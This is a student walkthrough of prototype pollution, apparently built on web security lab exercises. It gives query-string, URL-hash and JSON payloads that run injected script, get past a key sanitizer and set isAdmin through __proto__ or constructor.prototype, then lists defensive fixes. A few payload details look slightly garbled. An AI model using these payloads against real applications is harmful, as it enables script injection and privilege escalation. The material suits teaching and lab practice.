# Prototype Pollution — Beginner Student Walkthrough

Prototype pollution happens when an app lets untrusted input add or change properties on a base object (`Object.prototype`), and other objects inherit those properties by mistake.

Think of a shared base blueprint: if you sneak a property onto the blueprint, new objects created from it can pick up that property if the code doesn't check carefully.

---

## Client-Side Labs (Browser & URL)

### Lab 1 — Polluting `value` via query string
- **What happens:** Input in the URL is parsed into object properties and reaches `Object.prototype` because `value` isn't already set on the target object.
- **Example payload:**
  ```text
  /?__proto__[value]=foo
  ```
- **What to look for:** See how the polluted property gets read where a default or missing property was expected.

### Lab 2 — Polluting `transport_url`
- **What happens:** A configuration object reads `transport_url`, which is not defined on it directly, so it falls back to the prototype chain.
- **Example payload:**
  ```text
  /?__proto__[transport_url]=data:.alert(1);
  ```
- **What to look for:** Notice how a script or loader uses `transport_url` once that key exists on the prototype.

### Lab 3 — Polluting into `eval()`
- **What happens:** Code passes an undefined property (`manager.sequence`) into `eval()`. Polluting `sequence` injects code into that evaluation path.
- **Example payload:**
  ```text
  /?__proto__.sequence=alert(1)-
  ```
- **What to look for:** Trace where `manager.sequence` is read before `eval()` runs, and see why `-` helps balance the surrounding expression.

### Lab 4 — Bypassing a key sanitizer
- **What happens:** A sanitizer cleans `__proto__` once, so nesting `__proto__` inside another string lets the cleaned result spell `__proto__` after filtering.
- **Example payload:**
  ```text
  /?__pro__proto__to__[transport_url]=data:,alert(1);
  ```
- **What to look for:** Compare what the sanitizer removes against what remains after the filter finishes.

### Lab 6 — DOM pollution via URL hash & `hitCallback`
- **What happens:** A script reads the URL hash (`#...`) and passes a callback property (`hitCallback`) into a vulnerable sink. **DOM Invader** helps spot sources and sinks in the browser.
- **Example payload:**
  ```html
  <script>
    location = "[https://YOUR-LAB-ID.web-security-academy.net/#__proto](https://YOUR-LAB-ID.web-security-academy.net/#__proto)__[hitCallback]=alert%28document.cookie%29";
  </script>
  ```
- **What to look for:** Watch how hash parameters are parsed and where `hitCallback` is invoked.

---

## Server-Side Labs (JSON & Object Merging)

### Lab 5 — Polluting `isAdmin` via JSON body
- **What happens:** `POST /my-account/change-address` merges JSON data into an object without blocking `__proto__`, allowing a flag like `isAdmin` to be inherited.
- **Example JSON:**
  ```json
  {
    "__proto__": {
      "isAdmin": true
    }
  }
  ```
- **What to look for:** Check whether authorization or role checks read `isAdmin` from an object that inherits from `Object.prototype`.

### Lab 7 — Polluting HTTP `status`
- **What happens:** Server error or response logic reads a `status` property (expected between `400` and `599`), and polluting `status` changes how responses behave.
- **Example JSON:**
  ```json
  {
    "__proto__": {
      "status": 555
    }
  }
  ```
- **What to look for:** Observe how changing `status` alters the server's response handling.

### Lab 8 — Polluting via `constructor.prototype`
- **What happens:** Instead of `__proto__`, the payload accesses `constructor` and then `prototype` to reach the shared prototype object.
- **Step 1 — Test behavior (for example, formatting spacing):**
  ```json
  {
    "constructor": {
      "prototype": {
      "json spaces": 10
      }
    }
  }
  ```
- **Step 2 — Escalate once confirmed:**
  ```json
  {
    "constructor": {
      "prototype": {
        "isAdmin": true
      }
    }
  }
  ```
- **What to look for:** Start with a safe observable change to confirm pollution works before testing privilege or state impact.

---

## Quick Beginner Checklist

1. **Find the input parser:** Where does URL query, `#hash`, or JSON body turn into an object?
2. **Test safely first:** Check if harmless test keys or harmless behavior changes appear.
3. **Find the sink:** Where does the app read a missing property and pass it to code execution, a URL/script sink, or an auth/status check?
4. **Understand the fix:** Apps prevent this by using `Map` or `Object.create(null)`, checking `Object.hasOwn()`, validating schemas, and blocking dangerous keys (`__proto__`, `constructor`, `prototype`).
